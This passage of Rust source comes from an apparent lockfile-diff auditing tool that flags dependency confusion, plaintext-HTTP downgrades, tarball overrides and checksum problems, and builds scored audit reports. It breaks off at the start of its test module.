fn same_git_repo_ignoring_http_scheme(a: &str, b: &str) -> bool {
    if a == b {
        return true;
    }
    fn strip(u: &str) -> Option<&str> {
        if u.get(..8)
            .is_some_and(|p| p.eq_ignore_ascii_case("https://"))
        {
            Some(&u[8..])
        } else if u
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("http://"))
        {
            Some(&u[7..])
        } else {
            None
        }
    }
    match (strip(a), strip(b)) {
        (Some(ra), Some(rb)) => ra == rb,
        _ => false,
    }
}

/// Parse a `trusted_registries` entry into `(lowercase_host, optional_non_root_path_prefix)`.
/// Entries using `http://` or invalid/ambiguous authorities return `None`.
fn parse_trusted_registry_entry(entry: &str) -> Option<(String, Option<String>)> {
    let t = entry.trim();
    if t.is_empty() {
        return None;
    }
    if t.contains("://") {
        let bare = t
            .strip_prefix("sparse+")
            .or_else(|| t.strip_prefix("registry+"))
            .unwrap_or(t);
        let host = https_registry_host(bare)?;
        let (_, rest) = bare.split_once("://")?;
        let path_part = rest
            .find('/')
            .map(|i| &rest[i..])
            .unwrap_or("")
            .split(['?', '#'])
            .next()
            .unwrap_or("");
        let trimmed_path = path_part.trim_end_matches('/');
        let prefix = if trimmed_path.is_empty() {
            None
        } else {
            Some(trimmed_path.to_string())
        };
        Some((host, prefix))
    } else {
        let (raw_host, raw_path) = match t.split_once('/') {
            Some((h, p)) => (h, p),
            None => (t, ""),
        };
        let host = raw_host.trim().to_ascii_lowercase();
        if host.is_empty()
            || host.contains('@')
            || host.contains('\\')
            || host.chars().any(|c| c.is_whitespace() || c.is_control())
        {
            return None;
        }
        let trimmed_path = raw_path.trim_matches('/');
        let prefix = if trimmed_path.is_empty() {
            None
        } else {
            Some(format!("/{trimmed_path}"))
        };
        Some((host, prefix))
    }
}

fn url_path_of(url: &str) -> &str {
    let trimmed = url.trim();
    let bare = trimmed
        .strip_prefix("sparse+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .unwrap_or(trimmed);
    let Some((_, rest)) = bare.split_once("://") else {
        return "";
    };
    rest.find('/')
        .map(|i| &rest[i..])
        .unwrap_or("")
        .split(['?', '#'])
        .next()
        .unwrap_or("")
}

fn is_url_in_trusted(url: &str, trusted: &[String], require_https: bool, is_tarball: bool) -> bool {
    let host = if require_https {
        https_registry_host(url)
    } else {
        any_registry_host(url)
    };
    let Some(host) = host else {
        return false;
    };
    let cand_path = url_path_of(url);
    let cand_path_trimmed = cand_path.trim_end_matches('/');
    trusted.iter().any(|t| {
        let Some((want_host, want_prefix)) = parse_trusted_registry_entry(t) else {
            return false;
        };
        if want_host != host {
            return false;
        }
        match want_prefix {
            None => true,
            Some(ref prefix) => {
                if is_tarball {
                    cand_path.starts_with(prefix.as_str())
                        && cand_path.as_bytes().get(prefix.len()) == Some(&b'/')
                } else {
                    cand_path_trimmed == prefix.as_str()
                        || (cand_path.starts_with(prefix.as_str())
                            && cand_path.as_bytes().get(prefix.len()) == Some(&b'/'))
                }
            }
        }
    })
}

/// Whether a `CustomRegistry` source points at a host (and configured path prefix, when any)
/// listed in policy `trusted_registries` over HTTPS. Plaintext `http://` sources are NEVER
/// treated as trusted.
pub fn is_trusted_registry_source(source: &PackageSource, trusted: &[String]) -> bool {
    let PackageSource::CustomRegistry { url } = source else {
        return false;
    };
    is_url_in_trusted(url, trusted, true, false)
}

/// Whether `node` comes from an HTTPS host (and configured path prefix, when any) in
/// `trusted_registries`, including npm/pnpm corporate registry mirrors whose tarball URLs strictly
/// match canonical `/<pkg>/-/<leaf>-<version>.tgz` layout with zero tarball-name/version mismatch.
fn is_trusted_registry_node(node: &PackageNode, trusted: &[String]) -> bool {
    match &node.source {
        PackageSource::CustomRegistry { url } => is_url_in_trusted(url, trusted, true, false),
        PackageSource::TarballUrl { url }
            if node.key.ecosystem.registry_family() == RegistryFamily::Npm =>
        {
            node.flags.tarball_name_mismatch.is_none()
                && is_url_in_trusted(url, trusted, true, true)
                && matches_npm_registry_tarball_layout(&node.key.name, &node.key.version, url, true)
                    .is_ok()
        }
        _ => false,
    }
}

fn is_trusted_old_source(source: &PackageSource, eco: Ecosystem, trusted: &[String]) -> bool {
    match source {
        PackageSource::CustomRegistry { url } => is_url_in_trusted(url, trusted, true, false),
        PackageSource::TarballUrl { url } if eco.registry_family() == RegistryFamily::Npm => {
            is_url_in_trusted(url, trusted, true, true)
        }
        _ => false,
    }
}

/// Compute the severity `node.source` would receive if its transport were `https://`.
/// Plaintext `http://` only ever *raises* severity to at least High (35) and must never
/// downgrade a Critical (45) non-official tarball URL or tarball name/version mismatch.
fn https_equivalent_source_severity(
    node: &PackageNode,
    opts: &AuditOptions,
) -> Option<(Severity, u8, &'static str)> {
    if node.flags.tarball_name_mismatch.is_some() {
        return Some((
            Severity::Critical,
            45,
            "tarball package-name/version mismatch",
        ));
    }
    match &node.source {
        PackageSource::TarballUrl { url } => {
            if node.key.ecosystem.registry_family() == RegistryFamily::Npm {
                if let Some(host) = any_registry_host(url) {
                    if OFFICIAL_NPM_HOSTS.contains(&host.as_str()) {
                        return None;
                    }
                    if is_url_in_trusted(url, &opts.trusted_registries, false, true)
                        && matches_npm_registry_tarball_layout(
                            &node.key.name,
                            &node.key.version,
                            url,
                            true,
                        )
                        .is_ok()
                    {
                        return None;
                    }
                }
            }
            Some((Severity::Critical, 45, "non-official tarball URL"))
        }
        PackageSource::CustomRegistry { url } => {
            if is_official_host_url(url)
                || is_url_in_trusted(url, &opts.trusted_registries, false, false)
            {
                None
            } else {
                Some((Severity::High, 35, "non-official registry source"))
            }
        }
        PackageSource::Git { .. } => Some((Severity::High, 35, "git source override")),
        PackageSource::Path { .. } => Some((Severity::Medium, 20, "local path override")),
        PackageSource::OfficialRegistry { .. } | PackageSource::Workspace => None,
    }
}

/// Flag any changed official-registry node whose package name (within the lockfile's registry
/// family) collides with a workspace, path, git, custom-registry, or tarball package in base OR
/// head — even when the private/workspace copy remains in head alongside the public package.
fn check_dependency_confusion_collision(
    node: &PackageNode,
    diff: &GraphDiff,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    let PackageSource::OfficialRegistry { url } = &node.source else {
        return;
    };
    let norm = dependency_confusion_name_key(diff.ecosystem.registry_family(), &node.key.name);
    let Some(private_descs) = diff.private_sources_by_name.get(&norm) else {
        return;
    };
    let mut ev: Vec<String> = private_descs
        .iter()
        .map(|d| format!("colliding private/workspace source: {d}"))
        .collect();
    ev.push(format!("official source: {}", node.source.describe()));
    findings.push(make_finding(
        RuleId::Lrd002,
        Severity::High,
        35,
        node,
        format!(
            "Potential dependency confusion: {}@{} from official registry ({url}) collides with non-official/workspace package of the same name",
            node.key.name, node.key.version
        ),
        ev,
        intro_path,
        lf,
    ));
}

/// Evaluate generalized dependency-confusion switches, registry-host switches, and HTTPS -> HTTP
/// transport downgrades across both version updates and in-place mutations.
///
/// Returns `true` when this function emitted a specific switch/downgrade finding fully covering
/// `new_node.source` (preventing duplicate generic `check_node_source_override` findings).
/// Never suppresses a Critical classification of `new_node`.
#[allow(clippy::too_many_arguments)]
fn check_registry_host_switch(
    old_source: &PackageSource,
    new_node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    opts: &AuditOptions,
    is_in_place: bool,
    findings: &mut Vec<Finding>,
    emitted_dep_confusion: &mut bool,
) -> bool {
    match (old_source, &new_node.source) {
        // 1. Generalized dependency confusion: ANY non-official source moving to OfficialRegistry
        //    under the same package name is High LRD-002 regardless of `trusted_registries`.
        //    If the new official URL also has a Critical tarball mismatch, return `false` so
        //    the Critical mismatch finding is still emitted too.
        (
            PackageSource::CustomRegistry { .. }
            | PackageSource::Git { .. }
            | PackageSource::TarballUrl { .. }
            | PackageSource::Path { .. },
            PackageSource::OfficialRegistry { url },
        ) => {
            *emitted_dep_confusion = true;
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::High,
                35,
                new_node,
                format!(
                    "Potential dependency confusion: {}@{} switched from {} to official registry ({url})",
                    new_node.key.name,
                    new_node.key.version,
                    old_source.describe()
                ),
                vec![
                    format!("old source: {}", old_source.describe()),
                    format!("new source: {}", new_node.source.describe()),
                ],
                intro_path,
                lf,
            ));
            new_node.flags.tarball_name_mismatch.is_none()
        }
        // 2. HTTPS -> HTTP downgrade on version updates: severity is
        //    max(High, https-equivalent severity of new_node). For in-place mutations, defer to
        //    the in-place handler so switching a locked version away from an official registry to
        //    git+http:// or an untrusted http:// custom registry keeps Critical (45) severity.
        (old_s, new_s)
            if !is_in_place
                && source_url(old_s).is_some_and(is_https_url)
                && source_url(new_s).is_some_and(is_insecure_http_url) =>
        {
            let new_url = source_url(new_s).unwrap_or("");
            let https_sev = https_equivalent_source_severity(new_node, opts);
            let (severity, weight, reason) = match https_sev {
                Some((s, w, r)) if s > Severity::High => (s, w, Some(r)),
                _ => (Severity::High, 35, None),
            };
            let mut ev = vec![
                format!("old source: {}", old_s.describe()),
                format!("new source: {}", new_s.describe()),
            ];
            if let Some(r) = reason {
                ev.push(format!("{r}: {new_url}"));
            }
            if let Some(ref mismatch) = new_node.flags.tarball_name_mismatch {
                ev.push(mismatch.clone());
            }
            let summary = if severity == Severity::Critical {
                format!(
                    "HTTPS-to-HTTP transport downgrade to untrusted/mismatched tarball on {}@{} ({new_url})",
                    new_node.key.name, new_node.key.version
                )
            } else {
                format!(
                    "HTTPS-to-HTTP transport downgrade on {}@{} ({new_url})",
                    new_node.key.name, new_node.key.version
                )
            };
            findings.push(make_finding(
                RuleId::Lrd002,
                severity,
                weight,
                new_node,
                summary,
                ev,
                intro_path,
                lf,
            ));
            true
        }
        // 3. OfficialRegistry -> trusted custom registry (or trusted HTTPS npm mirror with valid
        //    tarball path layout): Medium audit notice.
        (
            PackageSource::OfficialRegistry { .. },
            PackageSource::CustomRegistry { url } | PackageSource::TarballUrl { url },
        ) if !is_insecure_http_url(url)
            && is_trusted_registry_node(new_node, &opts.trusted_registries) =>
        {
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::Medium,
                20,
                new_node,
                format!(
                    "Registry switch: {}@{} moved from official registry to trusted custom registry ({url})",
                    new_node.key.name, new_node.key.version
                ),
                vec![
                    format!("old source: {}", old_source.describe()),
                    format!("new source: {}", new_node.source.describe()),
                ],
                intro_path,
                lf,
            ));
            true
        }
        // 4. CustomRegistry/trusted-mirror(host_a) -> CustomRegistry/trusted-mirror(host_b).
        (
            PackageSource::CustomRegistry { url: old_u } | PackageSource::TarballUrl { url: old_u },
            PackageSource::CustomRegistry { url: new_u } | PackageSource::TarballUrl { url: new_u },
        ) if !is_insecure_http_url(new_u) => {
            let old_h = any_registry_host(old_u);
            let new_h = any_registry_host(new_u);
            if old_h != new_h {
                let both_trusted =
                    is_trusted_old_source(
                        old_source,
                        new_node.key.ecosystem,
                        &opts.trusted_registries,
                    ) && is_trusted_registry_node(new_node, &opts.trusted_registries);
                if both_trusted {
                    findings.push(make_finding(
                        RuleId::Lrd002,
                        Severity::Medium,
                        20,
                        new_node,
                        format!(
                            "Registry host switch between trusted registries on {}@{}: {} -> {}",
                            new_node.key.name,
                            new_node.key.version,
                            old_h.as_deref().unwrap_or(old_u),
                            new_h.as_deref().unwrap_or(new_u)
                        ),
                        vec![
                            format!("old source: {}", old_source.describe()),
                            format!("new source: {}", new_node.source.describe()),
                        ],
                        intro_path,
                        lf,
                    ));
                    return true;
                }
            }
            false
        }
        _ => false,
    }
}

fn check_node_source_override(
    node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    opts: &AuditOptions,
    findings: &mut Vec<Finding>,
) {
    // Plaintext http:// acts as a severity floor of High (35) and NEVER downgrades a Critical (45)
    // non-official tarball URL or tarball package-name/version mismatch.
    if let Some(url) = source_url(&node.source) {
        if is_insecure_http_url(url) {
            let https_sev = https_equivalent_source_severity(node, opts);
            let (severity, weight, reason) = match https_sev {
                Some((s, w, r)) if s > Severity::High => (s, w, Some(r)),
                _ => (Severity::High, 35, None),
            };
            let mut ev = vec![format!("insecure plaintext HTTP URL: {url}")];
            if let Some(r) = reason {
                ev.push(format!("{r}: {url}"));
            }
            if let Some(ref mismatch) = node.flags.tarball_name_mismatch {
                ev.push(mismatch.clone());
            }
            let summary = if severity == Severity::Critical {
                if node.flags.tarball_name_mismatch.is_some() {
                    format!(
                        "Insecure plaintext HTTP tarball package-name/version mismatch on {}@{} ({url})",
                        node.key.name, node.key.version
                    )
                } else {
                    format!(
                        "Insecure plaintext HTTP direct tarball URL override on {}@{} ({url})",
                        node.key.name, node.key.version
                    )
                }
            } else {
                format!(
                    "Insecure plaintext HTTP source on {}@{} ({url})",
                    node.key.name, node.key.version
                )
            };
            findings.push(make_finding(
                RuleId::Lrd002,
                severity,
                weight,
                node,
                summary,
                ev,
                intro_path,
                lf,
            ));
            return;
        }
    }
    if is_trusted_registry_node(node, &opts.trusted_registries) {
        return;
    }
    match &node.source {
        PackageSource::TarballUrl { url } => {
            let mut ev = vec![format!("non-official tarball URL: {url}")];
            if let Some(ref mismatch) = node.flags.tarball_name_mismatch {
                ev.push(mismatch.clone());
            }
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::Critical,
                45,
                node,
                format!(
                    "Direct URL tarball override on {}@{} ({url})",
                    node.key.name, node.key.version
                ),
                ev,
                intro_path,
                lf,
            ));
        }
        PackageSource::Git { url, .. } => {
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::High,
                35,
                node,
                format!(
                    "Git source override on {}@{} ({url})",
                    node.key.name, node.key.version
                ),
                vec![format!("source: {}", node.source.describe())],
                intro_path,
                lf,
            ));
        }
        PackageSource::CustomRegistry { url } => {
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::High,
                35,
                node,
                format!(
                    "Non-official registry/replace source on {}@{} ({url})",
                    node.key.name, node.key.version
                ),
                vec![format!("source: {}", node.source.describe())],
                intro_path,
                lf,
            ));
        }
        PackageSource::Path { path } => {
            findings.push(make_finding(
                RuleId::Lrd002,
                Severity::Medium,
                20,
                node,
                format!(
                    "Local path dependency override on {}@{} ({path})",
                    node.key.name, node.key.version
                ),
                vec![format!("local path: {path}")],
                intro_path,
                lf,
            ));
        }
        PackageSource::OfficialRegistry { .. } | PackageSource::Workspace => {
            if let Some(ref mismatch) = node.flags.tarball_name_mismatch {
                findings.push(make_finding(
                    RuleId::Lrd002,
                    Severity::Critical,
                    45,
                    node,
                    format!(
                        "Tarball package-name mismatch on {}@{}",
                        node.key.name, node.key.version
                    ),
                    vec![mismatch.clone()],
                    intro_path,
                    lf,
                ));
            }
        }
    }
}

fn check_node_external_artifacts(
    node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    if !node.flags.external_artifact_urls.is_empty() {
        let all_http_official = node
            .flags
            .external_artifact_urls
            .iter()
            .all(|u| is_insecure_http_url(u) && is_official_host_url(u));
        let (sev, weight, summary) = if all_http_official {
            (
                Severity::High,
                35,
                format!(
                    "Insecure plaintext HTTP artifact URL on {}@{}",
                    node.key.name, node.key.version
                ),
            )
        } else {
            (
                Severity::Critical,
                45,
                format!(
                    "External non-registry artifact URL on {}@{}",
                    node.key.name, node.key.version
                ),
            )
        };
        findings.push(make_finding(
            RuleId::Lrd002,
            sev,
            weight,
            node,
            summary,
            node.flags
                .external_artifact_urls
                .iter()
                .map(|u| format!("artifact URL outside HTTPS official registry: {u}"))
                .collect(),
            intro_path,
            lf,
        ));
    }
}

fn check_node_conflicting_hashes<'a>(
    node: &'a PackageNode,
    old_conflicts: Option<&[crate::model::HashConflict]>,
    intro_path: &[String],
    lf: &Option<String>,
    emitted: &mut HashSet<(&'a str, &'a str, &'a str)>,
    findings: &mut Vec<Finding>,
) {
    for conflict in &node.flags.conflicting_hashes {
        // Do not re-report an unchanged conflict that was already present in base.
        if old_conflicts.is_some_and(|prev| prev.iter().any(|p| p == conflict)) {
            continue;
        }
        if !emitted.insert((
            node.key.name.as_str(),
            node.key.version.as_str(),
            conflict.artifact_key.as_ref(),
        )) {
            continue;
        }
        let samples: Vec<&str> = conflict
            .sample_hashes
            .iter()
            .map(std::sync::Arc::as_ref)
            .collect();
        let ev = if conflict.total_distinct > samples.len() {
            format!(
                "observed {} distinct hashes (showing {}): {}, ...",
                conflict.total_distinct,
                samples.len(),
                samples.join(", ")
            )
        } else {
            format!("observed hashes: {}", samples.join(", "))
        };
        findings.push(make_finding(
            RuleId::Lrd001,
            Severity::Critical,
            45,
            node,
            format!(
                "Conflicting duplicate checksums in lockfile for {}@{} ({})",
                node.key.name, node.key.version, conflict.artifact_key
            ),
            vec![ev],
            intro_path,
            lf,
        ));
    }
}

fn check_node_unpinned_or_pseudo(
    node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    if node.flags.is_pseudo_version {
        findings.push(make_finding(
            RuleId::Lrd011,
            Severity::Medium,
            15,
            node,
            format!(
                "Untagged Go pseudo-version introduced: {}@{}",
                node.key.name, node.key.version
            ),
            vec![format!(
                "version '{}' is an untagged pseudo-version",
                node.key.version
            )],
            intro_path,
            lf,
        ));
    }
    check_node_unpinned_git(node, intro_path, lf, findings);
}

fn check_node_unpinned_git(
    node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    if let PackageSource::Git {
        url,
        rev,
        pinned: false,
    } = &node.source
    {
        findings.push(make_finding(
            RuleId::Lrd011,
            Severity::Medium,
            20,
            node,
            format!(
                "Unpinned git reference on {}@{} ({url})",
                node.key.name, node.key.version
            ),
            vec![format!(
                "git rev {:?} is not a 40/64-char immutable commit SHA",
                rev
            )],
            intro_path,
            lf,
        ));
    }
}

fn check_missing_checksum(
    node: &PackageNode,
    intro_path: &[String],
    lf: &Option<String>,
    opts: &AuditOptions,
    findings: &mut Vec<Finding>,
) {
    // Bundled dependencies (`inBundle`/`bundled`) inherit tarball integrity from their enclosing
    // parent package when the parser verified a hashed enclosing parent.
    if node.flags.in_bundle && node.flags.unhashed_artifacts.is_empty() {
        return;
    }
    if (matches!(
        node.source,
        PackageSource::OfficialRegistry { .. } | PackageSource::CustomRegistry { .. }
    ) || is_trusted_registry_node(node, &opts.trusted_registries))
        && node.checksums.is_empty()
    {
        findings.push(make_finding(
            RuleId::Lrd012,
            Severity::Medium,
            20,
            node,
            format!(
                "Missing cryptographic checksum on remote package {}@{}",
                node.key.name, node.key.version
            ),
            vec!["lockfile entry has no integrity/checksum field".to_string()],
            intro_path,
            lf,
        ));
    }
}

/// LRD-012 for an in-place mutation whose artifacts lost their checksum: the entry is still
/// locked to a remote artifact, but the installer can no longer verify what it downloads.
fn check_removed_checksums(m: &MutatedPackage, lf: &Option<String>, findings: &mut Vec<Finding>) {
    if m.checksums_removed.is_empty()
        || matches!(
            m.new_node.source,
            PackageSource::Workspace | PackageSource::Path { .. }
        )
    {
        return;
    }
    findings.push(make_finding(
        RuleId::Lrd012,
        Severity::Medium,
        20,
        &m.new_node,
        format!(
            "Checksum removed in place for {}@{}: {} no longer carries an integrity hash",
            m.new_node.key.name,
            m.new_node.key.version,
            m.checksums_removed.join(", ")
        ),
        m.checksums_removed
            .iter()
            .map(|ak| format!("artifact '{ak}' had a checksum in base and has none in head"))
            .collect(),
        &m.intro_path,
        lf,
    ));
}

#[allow(clippy::too_many_arguments)]
pub fn make_finding(
    rule_id: RuleId,
    severity: Severity,
    weight: u8,
    node: &PackageNode,
    summary: String,
    evidence: Vec<String>,
    intro_path: &[String],
    lockfile_path: &Option<String>,
) -> Finding {
    Finding {
        rule_id,
        severity,
        weight,
        ecosystem: node.key.ecosystem,
        package_name: node.key.name.clone(),
        package_version: node.key.version.clone(),
        summary,
        evidence,
        intro_path: intro_path.to_vec(),
        intro_path_lines: Vec::new(),
        line: node.line,
        lockfile_path: lockfile_path.clone(),
        suppressed: false,
        suppression_reason: None,
        non_suppressible: false,
    }
}

/// Assemble a deterministic, scored `AuditReport` from a `GraphDiff` and list of `Finding`s.
///
/// Scoring contract (bounded `0..=100`):
/// - Per-package score = `min(100, sum(active finding weights for that package))`.
/// - Overall PR score = `min(100, max_pkg_score + 10 * count(other packages with High/Critical))`.
pub fn build_report(
    diff: &GraphDiff,
    mut findings: Vec<Finding>,
    warnings: Vec<String>,
    opts: &AuditOptions,
) -> AuditReport {
    // Deterministic ordering: unsuppressed first, higher severity first, rule id asc, package asc.
    findings.sort_by(|a, b| {
        a.suppressed
            .cmp(&b.suppressed)
            .then_with(|| b.severity.cmp(&a.severity))
            .then_with(|| a.rule_id.cmp(&b.rule_id))
            .then_with(|| a.package_name.cmp(&b.package_name))
            .then_with(|| a.package_version.cmp(&b.package_version))
            .then_with(|| a.summary.cmp(&b.summary))
    });

    // Deduplicate identical (rule_id, package_name, package_version, summary) findings.
    findings.dedup_by(|a, b| {
        a.rule_id == b.rule_id
            && a.package_name == b.package_name
            && a.package_version == b.package_version
            && a.summary == b.summary
    });

    // Index computed blast-radius metrics by `(name, version)`, keeping the highest-impact
    // variant when multiple sources share `(name, version)`.
    let mut blast_by_pkg: HashMap<(&str, &str), &crate::model::BlastRadius> = HashMap::new();
    for (k, br) in &diff.blast_radii {
        let key = (k.name.as_str(), k.version.as_str());
        blast_by_pkg
            .entry(key)
            .and_modify(|cur| {
                let rank = |b: &crate::model::BlastRadius| {
                    (
                        b.blast_score,
                        b.affected_roots,
                        b.dependent_packages,
                        b.reachable_subtree,
                    )
                };
                if rank(br) > rank(cur) {
                    *cur = br;
                }
            })
            .or_insert(br);
    }

    // Aggregate per-package risk scores (unsuppressed findings only).
    let mut pkg_map: BTreeMap<(String, String), PackageRisk> = BTreeMap::new();
    for f in findings.iter().filter(|f| !f.suppressed) {
        let entry = pkg_map
            .entry((f.package_name.clone(), f.package_version.clone()))
            .or_insert_with(|| PackageRisk {
                ecosystem: f.ecosystem,
                name: f.package_name.clone(),
                version: f.package_version.clone(),
                score: 0,
                max_severity: f.severity,
                finding_count: 0,
                intro_path: f.intro_path.clone(),
                blast_radius: blast_by_pkg
                    .get(&(f.package_name.as_str(), f.package_version.as_str()))
                    .map(|br| (*br).clone()),
            });
        entry.score = entry.score.saturating_add(f.weight).min(100);
        if f.severity > entry.max_severity {
            entry.max_severity = f.severity;
        }
        entry.finding_count += 1;
        if entry.intro_path.is_empty() && !f.intro_path.is_empty() {
            entry.intro_path = f.intro_path.clone();
        }
    }

    let mut package_risks: Vec<PackageRisk> = pkg_map.into_values().collect();
    package_risks.sort_by(|a, b| {
        b.score
            .cmp(&a.score)
            .then_with(|| b.max_severity.cmp(&a.max_severity))
            .then_with(|| a.name.cmp(&b.name))
    });

    let max_severity = findings
        .iter()
        .filter(|f| !f.suppressed)
        .map(|f| f.severity)
        .max();

    let max_pkg_score = package_risks.first().map(|p| p.score).unwrap_or(0);
    let extra_high_pkgs = package_risks
        .iter()
        .skip(1)
        .filter(|p| p.max_severity >= Severity::High)
        .count()
        .min(10) as u8;
    let overall_score = max_pkg_score
        .saturating_add(extra_high_pkgs.saturating_mul(10))
        .min(100);

    let verdict = match (max_severity, opts.fail_on) {
        (Some(ms), Some(threshold)) if ms >= threshold => Verdict::Fail,
        (Some(ms), _) if ms >= Severity::Medium => Verdict::Warn,
        _ => Verdict::Pass,
    };

    // Propagate per-hop `intro_path_lines` from the diff onto findings whose `intro_path`
    // matches a changed head package so SARIF `codeFlows` carry exact lockfile line numbers.
    type HopPathKey<'a> = (&'a str, &'a str, &'a [String]);
    type HopLines<'a> = &'a [Option<usize>];
    let mut hop_lines_by_path: HashMap<HopPathKey<'_>, HopLines<'_>> = HashMap::new();
    let mut hop_lines_by_pkg: HashMap<(&str, &str), HopLines<'_>> = HashMap::new();
    for a in &diff.added {
        if !a.intro_path_lines.is_empty() {
            hop_lines_by_path.insert(
                (
                    a.node.key.name.as_str(),
                    a.node.key.version.as_str(),
                    a.intro_path.as_slice(),
                ),
                a.intro_path_lines.as_slice(),
            );
            hop_lines_by_pkg
                .entry((a.node.key.name.as_str(), a.node.key.version.as_str()))
                .or_insert(a.intro_path_lines.as_slice());
        }
    }
    for u in &diff.updated {
        if !u.intro_path_lines.is_empty() {
            for nn in &u.new_nodes {
                hop_lines_by_path.insert(
                    (
                        nn.key.name.as_str(),
                        nn.key.version.as_str(),
                        u.intro_path.as_slice(),
                    ),
                    u.intro_path_lines.as_slice(),
                );
                hop_lines_by_pkg
                    .entry((nn.key.name.as_str(), nn.key.version.as_str()))
                    .or_insert(u.intro_path_lines.as_slice());
            }
        }
    }
    for m in &diff.mutated_in_place {
        if !m.intro_path_lines.is_empty() {
            hop_lines_by_path.insert(
                (
                    m.new_node.key.name.as_str(),
                    m.new_node.key.version.as_str(),
                    m.intro_path.as_slice(),
                ),
                m.intro_path_lines.as_slice(),
            );
            hop_lines_by_pkg
                .entry((
                    m.new_node.key.name.as_str(),
                    m.new_node.key.version.as_str(),
                ))
                .or_insert(m.intro_path_lines.as_slice());
        }
    }
    for f in &mut findings {
        if f.intro_path_lines.is_empty() && !f.intro_path.is_empty() {
            if let Some(lines) = hop_lines_by_path
                .get(&(
                    f.package_name.as_str(),
                    f.package_version.as_str(),
                    f.intro_path.as_slice(),
                ))
                .or_else(|| {
                    hop_lines_by_pkg.get(&(f.package_name.as_str(), f.package_version.as_str()))
                })
            {
                if lines.len() == f.intro_path.len() {
                    f.intro_path_lines = lines.to_vec();
                }
            }
        }
    }

    // Index active rule IDs per `(package_name, package_version)` for SBOM delta annotations.
    let mut rules_by_pkg: HashMap<(&str, &str), Vec<RuleId>> = HashMap::new();
    for f in findings.iter().filter(|f| !f.suppressed) {
        let list = rules_by_pkg
            .entry((f.package_name.as_str(), f.package_version.as_str()))
            .or_default();
        if !list.contains(&f.rule_id) {
            list.push(f.rule_id);
        }
    }
    for list in rules_by_pkg.values_mut() {
        list.sort();
    }

    // Assemble deterministic `SbomDelta` sorted by the total 6-tuple
    // `(lockfile_path, registry_family, name, version, source_key, change)`.
    let mut delta_packages: Vec<crate::model::PackageDelta> = Vec::new();
    let push_delta = |out: &mut Vec<crate::model::PackageDelta>,
                      node: &PackageNode,
                      change: crate::model::DeltaChangeKind,
                      old_version: Option<String>,
                      intro_path: &[String]| {
        let rule_ids = rules_by_pkg
            .get(&(node.key.name.as_str(), node.key.version.as_str()))
            .cloned()
            .unwrap_or_default();
        let blast_radius = diff.blast_radii.get(&node.key).cloned();
        out.push(crate::model::PackageDelta {
            lockfile_path: opts.lockfile_path.clone(),
            ecosystem: node.key.ecosystem,
            registry_family: node.key.ecosystem.registry_family(),
            name: node.key.name.clone(),
            raw_name: Some(node.raw_name.clone()),
            version: node.key.version.clone(),
            old_version,
            source_key: node.key.source_key.clone(),
            source: node.source.clone(),
            change,
            direct: node.direct,
            checksums: node.checksums.values().cloned().collect(),
            intro_path: intro_path.to_vec(),
            blast_radius,
            rule_ids,
        });
    };
    for a in &diff.added {
        push_delta(
            &mut delta_packages,
            &a.node,
            crate::model::DeltaChangeKind::Added,
            None,
            &a.intro_path,
        );
    }
    for u in &diff.updated {
        let old_ver = if u.old_nodes.is_empty() {
            None
        } else {
            Some(
                u.old_nodes
                    .iter()
                    .map(|n| n.key.version.as_str())
                    .collect::<Vec<_>>()
                    .join(", "),
            )
        };
        for nn in &u.new_nodes {
            push_delta(
                &mut delta_packages,
                nn,
                crate::model::DeltaChangeKind::Updated,
                old_ver.clone(),
                &u.intro_path,
            );
        }
    }
    for m in &diff.mutated_in_place {
        push_delta(
            &mut delta_packages,
            &m.new_node,
            crate::model::DeltaChangeKind::Mutated,
            Some(m.old_node.key.version.clone()),
            &m.intro_path,
        );
    }
    for r in &diff.removed {
        push_delta(
            &mut delta_packages,
            &r.node,
            crate::model::DeltaChangeKind::Removed,
            None,
            &[],
        );
    }
    delta_packages.sort_by(|a, b| {
        a.lockfile_path
            .cmp(&b.lockfile_path)
            .then_with(|| a.registry_family.cmp(&b.registry_family))
            .then_with(|| a.name.cmp(&b.name))
            .then_with(|| a.version.cmp(&b.version))
            .then_with(|| a.source_key.cmp(&b.source_key))
            .then_with(|| a.change.cmp(&b.change))
    });
    let sbom_delta = Some(crate::model::SbomDelta {
        packages: delta_packages,
    });

    AuditReport {
        schema_version: "1.0".to_string(),
        ecosystem: diff.ecosystem,
        lockfile_path: opts.lockfile_path.clone(),
        transparency_mode: opts.transparency_mode,
        evaluated_at: format_rfc3339_utc(opts.evaluated_at_unix),
        fail_on: opts.fail_on,
        verdict,
        overall_score,
        max_severity,
        summary: diff.summary.clone(),
        package_risks,
        findings,
        warnings,
        transparency: TransparencyReport::default(),
        go_requirement_changes: diff.go_selection_changes.clone(),
        archive_coverage: ArchiveCoverage::default(),
        sbom_delta,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::audit_lockfile_diff_with_provider;
    use crate::transparency::{build_signed_go_sumdb_proof, EvidenceBundleProvider};
    use std::cell::RefCell;

    const MUX_ZIP: &str = "h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY=";
    const MUX_MOD: &str = "h1:AKf9I4AEqPTmMytcMc0KkNouC66V3BtZ4qD5fmWSiMQ=";
    const GO_BASE: &str =
        "golang.org/x/sync v0.10.0 h1:AAAA=\ngolang.org/x/sync v0.10.0/go.mod h1:BBBB=\n";

    fn mux_record() -> String {
        format!("github.com/gorilla/mux v1.8.1 {MUX_ZIP}\ngithub.com/gorilla/mux v1.8.1/go.mod {MUX_MOD}\n")
    }

    fn mux_bundle() -> (EvidenceBundleProvider, String) {
        let proof = build_signed_go_sumdb_proof(
            [0x42u8; 32],
            "sum.example.test",
            &mux_record(),
            Some("golang.org/x/sync v0.10.0 h1:AAAA=\n"),
        );
        let key = proof.verifier_key.clone().unwrap();
